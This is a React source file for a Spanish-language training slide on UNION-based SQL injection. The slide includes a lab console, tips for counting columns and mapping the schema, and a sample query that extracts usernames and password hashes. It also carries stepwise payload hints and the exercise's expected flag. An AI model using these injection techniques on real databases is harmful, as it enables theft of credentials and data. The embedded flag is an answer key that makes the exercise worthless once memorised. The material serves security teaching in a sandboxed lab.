import { SlideShell, CodeBlock } from '@/components/SlideUI';
import { SqlConsole } from '@/components/SqlConsole';
import { Target, Lightbulb, Layers, ChevronRight } from 'lucide-react';
import type { QueryResult, SchemaInfo } from '@/hooks/useSqlEngine';

interface ExerciseSlideProps {
  number: number;
  total: number;
  executeFn: (sql: string) => Promise<QueryResult>;
  schema: SchemaInfo;
  ready: boolean;
}

export function SlideUnionBased({ number, total, executeFn, schema, ready }: ExerciseSlideProps) {
  return (
    <SlideShell
      section="Ataques In-Band"
      title="UNION-Based SQL Injection"
      subtitle="Combinar conjuntos de resultados para exfiltrar datos arbitrarios"
      number={number}
      total={total}
      accent="red"
    >
      <div className="grid lg:grid-cols-[1fr_1.1fr] gap-5">
        <div className="space-y-4">
          <div className="rounded-xl border border-slate-700/50 bg-slate-900/30 p-4">
            <h3 className="text-sm font-semibold text-white mb-2 flex items-center gap-2">
              <Layers className="w-4 h-4 text-red-400" /> El operador UNION
            </h3>
            <p className="text-xs text-slate-400 leading-relaxed mb-2">
              <code className="text-red-400 font-mono">UNION</code> combina los resultados de dos
              <code className="text-slate-300 font-mono"> SELECT</code> en un único conjunto, eliminando duplicados.
              <code className="text-red-400 font-mono"> UNION ALL</code> los preserva y es más rápido.
            </p>
            <CodeBlock
              code={`SELECT name, price FROM products
WHERE category = 'Peripherals'
UNION ALL
SELECT username, password_hash FROM users;`}
              title="Estructura de la inyección"
              highlightLines={[3, 4, 5]}
            />
          </div>

          <div className="grid grid-cols-2 gap-3">
            <div>
              <h4 className="text-xs font-semibold text-slate-300 mb-2">Técnica 1: ORDER BY</h4>
              <CodeBlock
                code={`ORDER BY 1--  ✓
ORDER BY 2--  ✓
ORDER BY 3--  ✗ ERROR
-- → hay 2 columnas`}
              />
            </div>
            <div>
              <h4 className="text-xs font-semibold text-slate-300 mb-2">Técnica 2: NULLs</h4>
              <CodeBlock
                code={`UNION SELECT NULL--       ✗
UNION SELECT NULL,NULL--   ✓
-- → 2 columnas`}
              />
            </div>
          </div>

          <div className="rounded-xl border border-slate-700/50 bg-slate-900/30 p-4">
            <h4 className="text-xs font-semibold text-slate-300 mb-2">Information Schema</h4>
            <p className="text-xs text-slate-400 leading-relaxed">
              PostgreSQL expone el catálogo mediante vistas ANSI:
              <code className="font-mono text-slate-300 ml-1">information_schema.tables</code> lista tablas,
              <code className="font-mono text-slate-300 ml-1">.columns</code> lista columnas con tipos.
              Permite <strong className="text-slate-200">mapear todo el esquema</strong> sin conocimiento previo.
            </p>
          </div>
        </div>

        <div className="space-y-3">
          <div className="rounded-xl border border-red-800/40 bg-red-950/10 p-4">
            <div className="flex items-start gap-3">
              <Target className="w-5 h-5 text-red-400 flex-shrink-0 mt-0.5" />
              <div>
                <h4 className="text-sm font-semibold text-red-400 mb-1">Ejercicio 2</h4>
                <p className="text-xs text-slate-400 leading-relaxed mb-1">
                  App busca productos: <code className="font-mono text-slate-300">SELECT name, price FROM products WHERE category = '&lt;input&gt;'</code>
                </p>
                <p className="text-xs text-slate-400">
                  <strong className="text-amber-400">Objetivo:</strong> Exfiltra <code className="font-mono text-amber-300">sqli_flag_1</code> con UNION.
                </p>
              </div>
            </div>
          </div>

          <div className="rounded-xl border border-blue-800/40 bg-blue-950/10 p-4">
            <div className="flex items-start gap-3">
              <Lightbulb className="w-4 h-4 text-blue-400 flex-shrink-0 mt-0.5" />
              <div>
                <h4 className="text-xs font-semibold text-blue-400 mb-1.5">Estrategia</h4>
                <div className="space-y-1">
                  {[
                    "Cierra el string con '",
                    'UNION SELECT flag_key, flag_value FROM flag_secrets',
                    "Filtra: WHERE flag_key = 'sqli_flag_1'",
                    'Comenta el resto con --',
                  ].map((step, i) => (
                    <div key={i} className="flex items-start gap-2 text-xs text-slate-400">
                      <ChevronRight className="w-3 h-3 text-blue-500 flex-shrink-0 mt-0.5" />
                      <code className="font-mono text-slate-300">{step}</code>
                    </div>
                  ))}
                </div>
              </div>
            </div>
          </div>

          {ready ? (
            <SqlConsole
              executeFn={executeFn}
              schema={schema}
              title="UNION-Based — Laboratorio"
              initialQuery={`-- Query normal:
SELECT name, price FROM products WHERE category = 'Peripherals';

-- Tu payload: reemplaza el input
-- SELECT name, price FROM products WHERE category = 'PAYLOAD';`}
              expectedFlag="SQLI{un10n_b4s3d_4tt4ck_m4st3r}"
              hint="UNION SELECT + comentario --"
              height="h-40"
            />
          ) : (
            <div className="glass rounded-xl p-8 text-center text-slate-500 text-sm">Cargando PostgreSQL...</div>
          )}

          <div className="grid grid-cols-3 gap-2">
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Tipo</div>
              <div className="text-xs font-mono text-red-400 mt-0.5">In-Band</div>
            </div>
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Columnas</div>
              <div className="text-xs font-mono text-amber-400 mt-0.5">2</div>
            </div>
            <div className="rounded-lg border border-slate-700/40 bg-slate-900/30 p-2.5 text-center">
              <div className="text-xs text-slate-500">Flag</div>
              <div className="text-xs font-mono text-green-400 mt-0.5">sqli_flag_1</div>
            </div>
          </div>
        </div>
      </div>
    </SlideShell>
  );
}
